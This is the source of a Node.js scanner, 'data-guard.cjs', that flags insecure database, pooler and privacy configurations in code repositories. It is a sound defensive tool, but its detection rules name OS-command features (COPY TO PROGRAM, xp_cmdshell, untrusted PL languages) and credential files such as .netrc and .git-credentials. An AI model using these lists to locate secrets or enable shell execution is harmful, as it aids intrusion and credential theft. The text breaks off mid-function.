/**
 * data-guard.cjs (sevia v2.2.1)
 * Repository: https://github.com/adnan-rabban/sevia | License: MIT
 * Standalone zero-dependency database data-plane, migration/pool, and
 * Privacy-by-Code attack-surface inventory and evidence-based findings validator.
 *
 * Usage:
 *   node data-guard.cjs inventory [targetDir] [--max-entries <N>] [--max-red-flags <N>] [--include-tests] [--fail-on-red-flags]
 *   node data-guard.cjs validate <findings.json> --root <dir> [--allow-unverified-locations] [--require-snippet]
 *   node data-guard.cjs self-test
 */

'use strict';

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const IGNORE_DIRS = new Set([
  '.git',
  'node_modules',
  'coverage',
  '.terraform',
  '.terragrunt-cache',
  '.pulumi',
  'cdk.out',
  'Pods',
  'DerivedData',
  '__pycache__',
  '.venv',
  'venv',
  'vendor',
  '.dart_tool',
  '.gradle',
]);
const BUILD_OUTPUT_DIRS = new Set(['dist', 'build', 'out', 'target', 'bin', 'obj']);
const PROJECT_MANIFEST_NAMES = new Set([
  'package.json',
  'Cargo.toml',
  'pom.xml',
  'build.gradle',
  'build.gradle.kts',
  'settings.gradle',
  'settings.gradle.kts',
  'pyproject.toml',
  'setup.py',
  'go.mod',
  'composer.json',
  'CMakeLists.txt',
  'Makefile',
  'pubspec.yaml',
  'tsconfig.json',
  'build.sbt',
  'schema.prisma',
  'alembic.ini',
  'flyway.conf',
  'liquibase.properties',
  'pg_hba.conf',
  'postgresql.conf',
  'redis.conf',
  'valkey.conf',
  'mongod.conf',
  'my.cnf',
  'mariadb.cnf',
]);
function isProjectManifestEntry(entry) {
  if (PROJECT_MANIFEST_NAMES.has(entry.name)) return true;
  if (entry.isFile() && /\.(?:csproj|fsproj|vbproj|sln|wixproj)$/i.test(entry.name)) return true;
  if (entry.isDirectory() && /\.(?:xcodeproj|xcworkspace)$/i.test(entry.name)) return true;
  return false;
}

const INSTALLED_SKILLS_DIR_RE = /(?:^|\/)\.[^/]+\/skills(?:\/|$)/i;
const MAX_FILE_BYTES = 2 * 1024 * 1024;
const MAX_LINE_LENGTH = 4096;
const DEFAULT_MAX_FILES = 15000;

// Deliberately excludes .rb/.erb so Ruby remains reported in coverage.unscanned_languages
const CODE_EXTS = new Set([
  '.sql',
  '.prisma',
  '.conf',
  '.cnf',
  '.ini',
  '.acl',
  '.properties',
  '.xml',
  '.sh',
  '.yml',
  '.yaml',
  '.json',
  '.toml',
  '.ts',
  '.tsx',
  '.js',
  '.jsx',
  '.mjs',
  '.cjs',
  '.mts',
  '.cts',
  '.py',
  '.go',
  '.php',
  '.java',
  '.cs',
  '.rs',
]);
const BACKTICK_MULTILINE_EXTS = new Set(['.ts', '.tsx', '.js', '.jsx', '.mjs', '.cjs', '.mts', '.cts', '.go']);
const C_STYLE_COMMENT_EXTS = new Set([
  '.ts',
  '.tsx',
  '.js',
  '.jsx',
  '.mjs',
  '.cjs',
  '.mts',
  '.cts',
  '.rs',
  '.cs',
  '.java',
  '.go',
  '.php',
  '.prisma',
]);
const HASH_COMMENT_EXTS = new Set(['.conf', '.cnf', '.ini', '.acl', '.properties', '.sh', '.bash', '.ps1', '.yml', '.yaml', '.toml', '.py']);
const YAML_EXTS = new Set(['.yml', '.yaml']);
const APP_CODE_EXTS = new Set(['.ts', '.tsx', '.js', '.jsx', '.mjs', '.cjs', '.mts', '.cts', '.py', '.go', '.php', '.java', '.cs', '.rs']);

const PG_HBA_FILE_RE = /^pg_hba[^/]*\.conf$/i;
const PG_CONF_FILE_RE = /^postgresql[^/]*\.conf$/i;
const PGBOUNCER_CONF_RE = /^pgbouncer[^/]*\.ini$/i;
const MYSQL_CONF_RE = /^(?:my|mysql|mysqld|mariadb)[^/]*\.(?:cnf|ini|conf)$/i;
const REDIS_CONF_RE = /^(?:redis|valkey)[^/]*\.conf$/i;
const MONGO_CONF_RE = /^mongod[^/]*\.(?:conf|ya?ml)$/i;
const SEARCH_CONF_RE = /^(?:elasticsearch|opensearch)[^/]*\.ya?ml$/i;
const DRIZZLE_CONF_RE = /^drizzle\.config\.(?:ts|js|mjs|cjs|mts|cts)$/i;
const ENV_FILE_RE = /^\.env(?:\.[a-z0-9._-]+)?$/i;
const ENV_TEMPLATE_RE = /^\.env(?:\.[a-z0-9._-]+)?\.(?:example|sample|template|dist)$/i;
const MIGRATION_DIR_RE = /(?:^|\/)(?:migrations?|prisma\/migrations|db\/migrate|flyway|liquibase)(?:\/|$)/i;

const TEST_DIR_RE = /(?:^|\/)(?:tests?(?:[_-][a-z0-9_-]+)?|__tests__|__mocks__|fixtures?|e2e)(?:\/|$)/i;
const TEST_FILE_RE = /(?:\.(?:test|spec|e2e)\.[^.]+$|_test\.(?:go|rs|py|sql)$)/i;
const BINARY_CREDENTIAL_EXTS = new Set(['.p12', '.pfx', '.jks', '.keystore', '.kdbx']);
const SENSITIVE_CREDENTIAL_EXTS = new Set(['.pem', '.key']);
const SENSITIVE_CREDENTIAL_BASENAME_RE =
  /^(?:credentials|\.npmrc|\.pypirc|\.netrc|\.git-credentials|service[-_]?account(?:[._-][a-z0-9_-]+)?\.json|gcp[-_]?credentials(?:[._-][a-z0-9_-]+)?\.json|firebase[-_]?adminsdk(?:[._-][a-z0-9_-]+)?\.json)$/i;

function isBinaryCredentialFile(ext) {
  return BINARY_CREDENTIAL_EXTS.has(ext);
}

function isSensitiveCredentialFile(ext, base) {
  if (SENSITIVE_CREDENTIAL_EXTS.has(ext)) return true;
  if (SENSITIVE_CREDENTIAL_BASENAME_RE.test(base)) return true;
  if (ENV_FILE_RE.test(base) && !ENV_TEMPLATE_RE.test(base)) return true;
  return false;
}

const RED_FLAGS_NOTE =
  'Heuristic single-line and bounded-block database/privacy pattern leads only (test/fixture files skipped unless --include-tests is set). Verify surrounding schema/runtime context and falsify in Pass 2 before reporting as EXPLOITABLE; not a replacement for live DB posture checks (pg_hba, RLS runtime tests, KMS/backup drills).';

const ENTRY_POINT_PATTERNS = [
  {
    type: 'sql_schema_auth_rls',
    regex:
      /\b(?:CREATE\s+POLICY|ROW\s+LEVEL\s+SECURITY|SECURITY\s+DEFINER|SECURITY\s+INVOKER|security_invoker|CREATE\s+ROLE|ALTER\s+ROLE|RESET\s+ROLE|default_transaction_read_only|scram-sha-256|local[_-]infile|secure[_-]file[_-]priv|xp_cmdshell|COPY\b[^\n;]*\bPROGRAM)\b|^\s*(?:hostssl|hostnossl|host|local)\s+\S+\s+\S+/i,
  },
  {
    type: 'nosql_cache_search_config',
    regex:
      /\b(?:protected-mode|requirepass|rename-command|tls-replication|tls-cluster|javascriptEnabled|bindIp|bindIpAll|xpack\.security|plugins\.security|allow\.everyone\.if\.no\.acl\.found|KAFKA_(?:CFG_)?ALLOW_EVERYONE_IF_NO_ACL_FOUND|KAFKA_(?:CFG_)?(?:ADVERTISED_)?LISTENERS|EVALSHA|QdrantClient|Pinecone|pgvector)\b|^\s*(?:user\s+default|authorization\s*:)|\$\b(?:where|function)\b/,
  },
  {
    type: 'db_tls_crypto_backup',
    regex:
      /\b(?:sslmode|ssl-mode|channel_binding|server_tls_sslmode|tlsAllowInvalidCertificates|tlsInsecure|pgp_sym_(?:encrypt|decrypt)|autoEncryption|keyVaultNamespace|pgaudit|auditLog|pg_dump|mysqldump|archive_command|pg_terminate_backend)\b/i,
  },
  {
    type: 'migration_orm_pool',
    regex:
      /\b(?:set_config|lock_timeout|statement_timeout|idle_in_transaction_session_timeout|CONCURRENTLY|\$queryRawUnsafe|sql\.raw|pool_mode|datasource\s+db)\b/,
  },
  {
    type: 'privacy_pii_lifecycle',
    regex:
      /\b(?:consent_ledger|retention_expires_at|expireAfterSeconds|DataDeletionRequested|subject_encryption_keys|erasure_receipts|legal_hold|crypto[_-]shred|dsar|right_to_erasure)\b/i,
  },
];

function isEnvFile(base) {
  return ENV_FILE_RE.test(base);
}

function isEnvTemplate(base) {
  return ENV_TEMPLATE_RE.test(base);
}

function isInsideYamlParentKey(codeLines, idx, parentRe, maxBack = 8) {
  const curIndent = codeLines[idx].search(/\S/);
  if (curIndent < 0) return false;
  for (let i = idx - 1; i >= Math.max(0, idx - maxBack); i--) {
    const line = codeLines[i];
    if (!line.trim()) continue;
    const indent = line.search(/\S/);
    if (indent < curIndent) {
      return parentRe.test(line);
    }
  }
  return false;
}

function isSecurityDefinerMissingSearchPath(codeLines, idx) {
  let start = Math.max(0, idx - 8);
  for (let i = idx - 1; i >= start; i--) {
    const t = codeLines[i].trim();
    if (/^(?:CREATE|ALTER|DROP|GRANT|REVOKE)\b/i.test(t)) {
      start = i;
      break;
    }
  }
  let end = Math.min(codeLines.length - 1, idx + 28);
  for (let i = idx + 1; i <= end; i++) {
    const t = codeLines[i].trim();
    if (/^(?:CREATE|ALTER|DROP|GRANT|REVOKE)\b/i.test(t)) {
      end = i - 1;
      break;
    }
  }
  const block = codeLines.slice(start, end + 1).join('\n');
  const spMatch = /\bSET\s+search_path\s*(?:=|\bTO\b)\s*([^\n;]+)/i.exec(block);
  if (!spMatch) return true;
  const spValue = spMatch[1].replace(/\b(?:AS|BEGIN|LANGUAGE|IMMUTABLE|STABLE|VOLATILE|STRICT|COST|ROWS)\b[\s\S]*$/i, '');
  if (/(?:^|[\s,'"])public(?:[\s,'",]|$)/i.test(spValue)) return true;
  return false;
}

function isTautologicalWriteRlsPolicy(codeLines, idx) {
  const parts = [];
  for (let i = idx; i < Math.min(codeLines.length, idx + 12); i++) {
    const line = codeLines[i];
    if (i > idx && /^\s*(?:CREATE|ALTER|DROP|GRANT|REVOKE)\b/i.test(line)) break;
    parts.push(line);
    if (line.includes(';')) break;
  }
  const stmt = parts.join('\n');
  // Read-only public catalog policies (FOR SELECT USING (true)) are legitimate and excluded
  if (/\bFOR\s+SELECT\b/i.test(stmt)) return false;
  return /\b(?:USING|WITH\s+CHECK)\s*\(\s*true\s*\)/i.test(stmt);
}

function isNonLocalDbTlsDisabled(codeLines, idx) {
  const line = codeLines[idx];
  if (/(?:localhost|127\.0\.0\.1|\[::1\]|::1\b|host\.docker\.internal)/i.test(line)) {
    return false;
  }
  return true;
}

function isHardcodedPgcryptoLiteral(codeLines, idx, match) {
  const snippet = match[0];
  const keyMatch = /,\s*'([^']{4,})'/.exec(snippet);
  if (!keyMatch) return false;
  const val = keyMatch[1].trim();
  if (/^(?:<[^>]+>|\$\{[^}]+\}|\$[0-9]+|REDACTED|\*{3,})$/i.test(val)) return false;
  return true;
}

function isOrmQueryLoggingContext(codeLines, idx, match) {
  const m = match[0];
  if (/^\s*logging\s*:/i.test(m)) {
    const start = Math.max(0, idx - 25);
    const end = Math.min(codeLines.length - 1, idx + 25);
    const windowText = codeLines.slice(start, end + 1).join('\n');
    return /\b(?:DataSource|TypeOrmModule|createConnection|Sequelize|typeorm|sequelize)\b/i.test(windowText);
  }
  if (/^\s*log\s*:\s*\[/i.test(m)) {
    const start = Math.max(0, idx - 15);
    const end = Math.min(codeLines.length - 1, idx + 15);
    const windowText = codeLines.slice(start, end + 1).join('\n');
    return /\b(?:PrismaClient|prisma)\b/i.test(windowText);
  }
  return true;
}

function isPgGrantToPublic(codeLines, idx, match) {
  const afterGrant = codeLines[idx].slice(match.index);
  const semiIdx = afterGrant.indexOf(';');
  const stmt = semiIdx >= 0 ? afterGrant.slice(0, semiIdx) : afterGrant;
  const tail = stmt.slice(match[0].length);
  const toMatch = /\bTO\s+([^\n;]+)$/i.exec(tail);
  if (!toMatch) return false;
  const granteeList = toMatch[1].replace(/\b(?:WITH\s+GRANT\s+OPTION|GRANTED\s+BY\b.*)$/i, '');
  return granteeList
    .split(',')
    .map((role) => role.trim().replace(/^["']|["']$/g, ''))
    .some((role) => /^PUBLIC$/i.test(role));
}

function isMongoBindAllInterfaces(codeLines, idx, match) {
  const inNet =
    /^\s*net\.(?:bindIp|bindIpAll)\s*:/i.test(codeLines[idx]) ||
    isInsideYamlParentKey(codeLines, idx, /^\s*net\s*:/i, 8);
  if (!inNet) return false;
  if (/\bbindIpAll\s*:\s*true\b/i.test(match[0])) return true;
  const rawIps = (match[1] || '').trim().replace(/^(['"])(.*)\1$/, '$2');
  return rawIps
    .split(',')
    .map((tok) => tok.trim())
    .some((ip) => ip === '0.0.0.0' || ip === '::');
}

const SENSITIVE_LOG_PROP_RE =
  /(?:->|\.)(?:password|passwd|passwordHash|password_hash|secret|secretKey|secret_key|clientSecret|client_secret|apiSecret|api_secret|privateKey|private_key|accessToken|access_token|refreshToken|refresh_token|idToken|id_token|creditCard|credit_card|cardNumber|card_number|cvv|cvc|ssn|getPassword\s*\(\s*\)|getSecret\s*\(\s*\)|getPrivateKey\s*\(\s*\)|getAccessToken\s*\(\s*\))\b/gi;

function isConsoleLogSensitiveField(codeLines, idx, match) {
  const openParenIdx = match.index + match[0].indexOf('(');
  if (openParenIdx < 0) return false;
  let argsText = '';
  let depth = 0;
  for (let look = idx; look < Math.min(codeLines.length, idx + 4); look++) {
    const ln = codeLines[look];
    const startCol = look === idx ? openParenIdx : 0;
    for (let i = startCol; i < ln.length; i++) {
      const ch = ln[i];
      if (ch === '(') {
        depth++;
        if (depth === 1) continue;
      } else if (ch === ')') {
        depth--;
        if (depth === 0) break;
      }
      if (depth >= 1) argsText += ch;
    }
    if (depth === 0) break;
    argsText += '\n';
  }
  SENSITIVE_LOG_PROP_RE.lastIndex = 0;
  let propMatch;
  while ((propMatch = SENSITIVE_LOG_PROP_RE.exec(argsText)) !== null) {
    const before = argsText.slice(0, propMatch.index);
    const after = argsText.slice(propMatch.index + propMatch[0].length);
    const receiverPrefix = before.replace(/[A-Za-z0-9_$?.[\]]+$/, '');
    if (
      /(?:Boolean|len|mask|redact|sanitize|hash|sha256|sha512|hmac|hmacSha256|bcrypt\.[A-Za-z0-9_]+)\s*\(\s*$/i.test(
        receiverPrefix
      )
    ) {
      continue;
    }
    if (/(?:\btypeof\s+|!!|!\s*\(?)\s*$/.test(receiverPrefix)) {
      continue;
    }
    if (/^\s*\??\.\s*(?:length|size|name|id|arn|version|type|keys|exists|isEmpty|isBlank|hasOwnProperty)\b/i.test(after)) {
      continue;
    }
    if (/^\s*(?:===?|!==?|!=|\?(?!\.)|\bis\s+(?:not\s+)?None\b)/.test(after)) {
      continue;
    }
    return true;
  }
  return false;
}

const RED_FLAG_RULES = [
  {
    id: 'pg_hba_trust_or_md5',
    rule: 'DAT-01',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => PG_HBA_FILE_RE.test(base),
    regex: /^\s*(?:host(?:ssl|nossl|gssenc|nogssenc)?|local)\b[^\n]*\s(?:trust|password|md5)(?:\s|$)/i,
    message: 'pg_hba.conf allows trust, plaintext password, or legacy md5 auth (require scram-sha-256 or peer/cert)',
  },
  {
    id: 'pg_hba_hostnossl',
    rule: 'DAT-02',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => PG_HBA_FILE_RE.test(base),
    regex: /^\s*hostnossl\b/i,
    message: 'pg_hba.conf explicitly permits unencrypted hostnossl TCP connections (use hostssl)',
  },
  {
    id: 'pg_ssl_off',
    rule: 'DAT-02',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => PG_CONF_FILE_RE.test(base),
    regex: /^\s*ssl\s*=\s*['"]?(?:off|false|0)['"]?\b/i,
    message: 'postgresql.conf disables TLS (ssl = off); enforce ssl = on with TLSv1.2+ / TLSv1.3',
  },
  {
    id: 'pg_security_definer_missing_search_path',
    rule: 'DAT-03',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex: /\bSECURITY\s+DEFINER\b/i,
    customCheck: (codeLines, idx) => isSecurityDefinerMissingSearchPath(codeLines, idx),
    message: 'SECURITY DEFINER routine does not pin a safe SET search_path (missing or includes public; pin SET search_path = "" or pg_catalog, app, pg_temp)',
  },
  {
    id: 'pg_grant_public_schema_create',
    rule: 'DAT-03',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex: /\bGRANT\s+(?:CREATE\s+ON\s+SCHEMA\s+["']?public["']?|ALL(?:\s+PRIVILEGES)?\s+ON\s+\S)/i,
    customCheck: (codeLines, idx, match) => isPgGrantToPublic(codeLines, idx, match),
    message: 'Grants CREATE on schema public or ALL PRIVILEGES to PUBLIC (enables object shadowing or unrestricted data access for every DB role)',
  },
  {
    id: 'pg_rls_tautological_write_policy',
    rule: 'DAT-04',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex: /\bCREATE\s+POLICY\b/i,
    customCheck: (codeLines, idx) => isTautologicalWriteRlsPolicy(codeLines, idx),
    message: 'Write/ALL RLS policy uses tautological USING (true) or WITH CHECK (true), bypassing tenant isolation',
  },
  {
    id: 'pg_disable_row_level_security',
    rule: 'DAT-04',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex: /\bALTER\s+TABLE\b[^\n;]*\bDISABLE\s+ROW\s+LEVEL\s+SECURITY\b/i,
    message: 'ALTER TABLE disables Row-Level Security (require ENABLE and FORCE ROW LEVEL SECURITY on multi-tenant tables)',
  },
  {
    id: 'pg_session_level_tenant_set',
    rule: 'DAT-04',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) =>
      ext === '.sql' ||
      ext === '.ts' ||
      ext === '.tsx' ||
      ext === '.js' ||
      ext === '.jsx' ||
      ext === '.mjs' ||
      ext === '.cjs' ||
      ext === '.mts' ||
      ext === '.cts' ||
      ext === '.py' ||
      ext === '.go' ||
      ext === '.php' ||
      ext === '.java' ||
      ext === '.cs' ||
      ext === '.rs',
    regex: /\bset_config\s*\(\s*['"]([^'"\n]{1,128})['"]\s*,\s*[^,\n]{1,256},\s*false\s*\)/i,
    customCheck: (_codeLines, _idx, match) => /(?:tenant|org_id|account_id|workspace|user_id)/i.test(match[1]),
    message: 'set_config(..., false) sets session-scoped tenant context that leaks across PgBouncer transaction pools (use is_local = true)',
  },
  {
    id: 'pg_copy_program_exec',
    rule: 'DAT-09',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex: /\bCOPY\b[^\n;]*\b(?:TO|FROM)\s+PROGRAM\b/i,
    message: 'PostgreSQL COPY ... TO/FROM PROGRAM executes OS shell commands from SQL',
  },
  {
    id: 'pg_untrusted_language',
    rule: 'DAT-03',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex: /\bLANGUAGE\s+['"]?(?:plpython\d*u|plperlu|plsh|pltclu)['"]?\b/i,
    message: 'Untrusted PostgreSQL procedural language (plpythonu/plperlu/plsh/pltclu) grants unrestricted host OS access',
  },
  {
    id: 'pg_pgcrypto_hardcoded_key',
    rule: 'DAT-07',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) =>
      ext === '.sql' ||
      ext === '.ts' ||
      ext === '.js' ||
      ext === '.mjs' ||
      ext === '.cjs' ||
      ext === '.mts' ||
      ext === '.cts' ||
      ext === '.py' ||
      ext === '.go' ||
      ext === '.php' ||
      ext === '.java' ||
      ext === '.cs' ||
      ext === '.rs',
    regex: /\bpgp_sym_(?:encrypt|decrypt)\s*\([^,\n]+,\s*'[^']{4,}'/i,
    customCheck: (codeLines, idx, match) => isHardcodedPgcryptoLiteral(codeLines, idx, match),
    message: 'Hardcoded string literal encryption key in pgp_sym_encrypt/decrypt (use KMS-wrapped keys via app AEAD or bound parameters)',
  },
  {
    id: 'mysql_local_infile_on',
    rule: 'DAT-09',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) => ext === '.cnf' || ext === '.ini' || ext === '.sql' || MYSQL_CONF_RE.test(base),
    regex: /\blocal[_-]infile\s*=\s*(?:(?:1|ON|true)\b|['"](?:1|ON|true)['"])/i,
    message: 'MySQL/MariaDB enables local_infile (allows rogue servers or clients to read arbitrary local files; set local_infile = OFF)',
  },
  {
    id: 'mysql_secure_file_priv_empty',
    rule: 'DAT-09',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) => ext === '.cnf' || ext === '.ini' || MYSQL_CONF_RE.test(base),
    regex: /^\s*secure[_-]file[_-]priv\s*=\s*(?:""|''|\s*)$/i,
    message: 'MySQL secure_file_priv is empty, permitting unrestricted SELECT INTO OUTFILE / LOAD_FILE filesystem access',
  },
  {
    id: 'mysql_grant_all_wildcard_host',
    rule: 'DAT-01',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex: /\bGRANT\s+ALL(?:\s+PRIVILEGES)?\s+ON\s+\*\.\*\s+TO\s+['"][^'"]+['"]@['"]%['"]/i,
    message: "MySQL grants ALL PRIVILEGES ON *.* to wildcard remote host '%' (scope privileges to app schema and VPC subnet)",
  },
  {
    id: 'mssql_xp_cmdshell_enabled',
    rule: 'DAT-09',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex: /\bsp_configure\s+['"]xp_cmdshell['"]\s*,\s*1\b/i,
    message: 'SQL Server enables xp_cmdshell (OS command execution from T-SQL; keep xp_cmdshell = 0)',
  },
  {
    id: 'redis_protected_mode_no',
    rule: 'DAT-05',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => REDIS_CONF_RE.test(base),
    regex: /^\s*protected-mode\s+no\b/i,
    message: 'Redis/Valkey disables protected-mode (set protected-mode yes and bind to private interface with ACL auth)',
  },
  {
    id: 'redis_bind_all_interfaces',
    rule: 'DAT-05',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => REDIS_CONF_RE.test(base),
    regex: /^\s*bind\s+(?:0\.0\.0\.0|::)(?:\s|$)/i,
    message: 'Redis/Valkey binds to all network interfaces (0.0.0.0 / ::); restrict bind to loopback or private VPC address',
  },
  {
    id: 'redis_acl_default_nopass_all',
    rule: 'DAT-05',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) => ext === '.acl' || REDIS_CONF_RE.test(base),
    regex: /^\s*user\s+default\s+on\b[^\n]*\bnopass\b[^\n]*\+@all\b/i,
    message: 'Redis/Valkey default ACL user is enabled with nopass and +@all (enables unauthenticated Lua EVAL/CONFIG RCE)',
  },
  {
    id: 'redis_tls_replication_or_cluster_disabled',
    rule: 'DAT-05',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => REDIS_CONF_RE.test(base),
    regex: /^\s*tls-(?:replication|cluster)\s+no\b/i,
    message: 'Redis/Valkey disables TLS on replication or cluster bus links (enforce tls-replication yes and tls-cluster yes)',
  },
  {
    id: 'kafka_allow_everyone_no_acl_or_plaintext_all',
    rule: 'DAT-02',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) =>
      !isEnvTemplate(base) && (ext === '.properties' || ext === '.conf' || YAML_EXTS.has(ext) || isEnvFile(base)),
    regex:
      /(?:^\s*(?:-\s*)?['"]?(?:allow\.everyone\.if\.no\.acl\.found|KAFKA_(?:CFG_)?ALLOW_EVERYONE_IF_NO_ACL_FOUND)\s*[:=]\s*['"]?true['"]?\b|^\s*(?:-\s*)?['"]?(?:(?:advertised\.)?listeners|KAFKA_(?:CFG_)?(?:ADVERTISED_)?LISTENERS)\s*[:=][^\n#]{0,512}(?<=[:=\s,'"])PLAINTEXT:\/\/(?:(?:0\.0\.0\.0|\[::\]|::)(?::\d+)?|:\d+)(?=$|[\s,'";]))/i,
    message: 'Kafka broker allows unauthenticated fallback ACLs or binds a PLAINTEXT listener on all interfaces (enforce SASL_SSL and allow.everyone.if.no.acl.found=false)',
  },
  {
    id: 'mongo_auth_disabled',
    rule: 'DAT-06',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) => MONGO_CONF_RE.test(base) || YAML_EXTS.has(ext),
    regex: /^\s*authorization\s*:\s*['"]?disabled['"]?\s*$/i,
    customCheck: (codeLines, idx) => isInsideYamlParentKey(codeLines, idx, /^\s*security\s*:/, 8),
    message: 'MongoDB security.authorization is disabled (enforce authorization: enabled with SCRAM-SHA-256 / x.509)',
  },
  {
    id: 'mongo_javascript_enabled',
    rule: 'DAT-06',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) => MONGO_CONF_RE.test(base) || YAML_EXTS.has(ext),
    regex: /^\s*javascriptEnabled\s*:\s*true\s*$/i,
    customCheck: (codeLines, idx) => isInsideYamlParentKey(codeLines, idx, /^\s*security\s*:/, 8),
    message: 'MongoDB enables server-side JavaScript ($where/$function); set security.javascriptEnabled: false',
  },
  {
    id: 'mongo_bind_all_interfaces',
    rule: 'DAT-06',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) => MONGO_CONF_RE.test(base) || YAML_EXTS.has(ext),
    regex: /^\s*(?:net\.)?(?:bindIp\s*:\s*([^\n#]+)|bindIpAll\s*:\s*true)\s*$/i,
    customCheck: (codeLines, idx, match) => isMongoBindAllInterfaces(codeLines, idx, match),
    message: 'MongoDB binds to all network interfaces (0.0.0.0, ::, or bindIpAll: true); restrict net.bindIp to loopback or private VPC address',
  },
  {
    id: 'mongo_tls_invalid_certs',
    rule: 'DAT-02',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => !isEnvTemplate(base),
    regex: /\b(?:tlsAllowInvalidCertificates|tlsInsecure|tlsAllowInvalidHostnames)\s*[:=]\s*true\b|\bsslValidate\s*:\s*false\b/i,
    message: 'Database/MongoDB TLS configuration disables certificate or hostname validation (allows MITM interception)',
  },
  {
    id: 'db_connection_tls_disabled',
    rule: 'DAT-02',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => !isEnvTemplate(base),
    regex:
      /(?:\bsslmode=(?:disable|allow|prefer)\b|\bPGSSLMODE\s*=\s*['"]?(?:disable|allow|prefer)['"]?\b|\bssl-mode\s*=\s*DISABLED\b|\bsslMode\s*[:=]\s*['"]?disabled['"]?|\buseSSL\s*=\s*false\b|\bserver_tls_sslmode\s*=\s*(?:disable|allow|prefer)\b)/i,
    customCheck: (codeLines, idx) => isNonLocalDbTlsDisabled(codeLines, idx),
    message: 'Non-local database connection/pooler disables or downgrades TLS (require sslmode=verify-full or VERIFY_IDENTITY)',
  },
  {
    id: 'db_tls_unverified_cert_or_require',
    rule: 'DAT-02',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => !isEnvTemplate(base),
    regex:
      /(?:\bsslmode=require\b|\bPGSSLMODE\s*=\s*(?:require\b|['"]require['"])|\bserver_tls_sslmode\s*=\s*require\b|\bTrustServerCertificate\s*[:=]\s*(?:(?:true|yes|1)\b|['"](?:true|yes|1)['"]))/i,
    customCheck: (codeLines, idx) => isNonLocalDbTlsDisabled(codeLines, idx),
    message: 'Database TLS uses sslmode=require or TrustServerCertificate=true without CA/hostname verification (upgrade to verify-full / TrustServerCertificate=false)',
  },
  {
    id: 'orm_prod_query_logging',
    rule: 'DAT-10',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) => !isEnvTemplate(base) && ext !== '.sql',
    regex:
      /(?:\bcreate_(?:async_)?engine\s*\([^\n]{0,512}\becho\s*=\s*True\b|\bSQLALCHEMY_ECHO\s*=\s*True\b|\blog\s*:\s*\[[^\]\n]{0,256}['"]query['"][^\]\n]{0,256}\]|\b(?:hibernate\.show_sql|spring\.jpa\.show-sql)\s*[:=]\s*(?:true\b|['"]true['"])|<property\s+name=["']hibernate\.show_sql["'][^>]{0,128}>\s*true\s*<\/property>|\blogging\s*:\s*(?:true\b|['"]all['"]))/i,
    customCheck: (codeLines, idx, match) => isOrmQueryLoggingContext(codeLines, idx, match),
    message: 'ORM/JPA full SQL query logging is enabled (leaks PII, tokens, and bind parameters to logs; disable in production)',
  },
  {
    id: 'elasticsearch_security_disabled',
    rule: 'DAT-06',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => SEARCH_CONF_RE.test(base),
    regex: /^\s*(?:xpack\.security\.enabled\s*:\s*false|plugins\.security\.disabled\s*:\s*true)\b/i,
    message: 'Elasticsearch/OpenSearch security plugin is disabled (leaves cluster open to unauthenticated reads and writes)',
  },
  {
    id: 'celery_pickle_serializer',
    rule: 'DAT-07',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.py' || ext === '.ini' || ext === '.toml' || ext === '.yml' || ext === '.yaml' || ext === '.json',
    regex: /\b(?:accept_content|task_serializer|result_serializer|CELERY_ACCEPT_CONTENT|CELERY_TASK_SERIALIZER|CELERY_RESULT_SERIALIZER)\b[^\n]*['"]pickle['"]/i,
    message: 'Celery worker enables pickle serialization (allows arbitrary RCE via compromised Redis/RabbitMQ broker; restrict to json)',
  },
  {
    id: 'console_log_sensitive_field',
    rule: 'DAT-10',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => APP_CODE_EXTS.has(ext),
    regex:
      /\b(?:console\.(?:log|info|warn|error|debug|trace)|(?:logger|log|logging)\.(?:log|info|warn|warning|error|debug|trace|fatal|critical|print|println|printf)|fmt\.(?:Print|Println|Printf))\s*\(/,
    customCheck: (codeLines, idx, match) => isConsoleLogSensitiveField(codeLines, idx, match),
    message: 'Application log call outputs a sensitive credential, token, or PII field (redact or omit secrets/PII from logs)',
  },
];

function maskXmlComments(rawLines) {
  let inXmlComment = false;
  return rawLines.map((lineText) => {
    if (lineText.length > MAX_LINE_LENGTH) {
      if (inXmlComment) {
        const end = lineText.indexOf('-->');
        if (end >= 0) {
          inXmlComment = false;
          return lineText.slice(end + 3);
        }
        return '';
      }
      return lineText;
    }
    if (!inXmlComment && !lineText.includes('<!--')) return lineText;
    let out = '';
    let idx = 0;
    while (idx < lineText.length) {
      if (inXmlComment) {
        const end = lineText.indexOf('-->', idx);
        if (end < 0) break;
        inXmlComment = false;
        out += ' ';
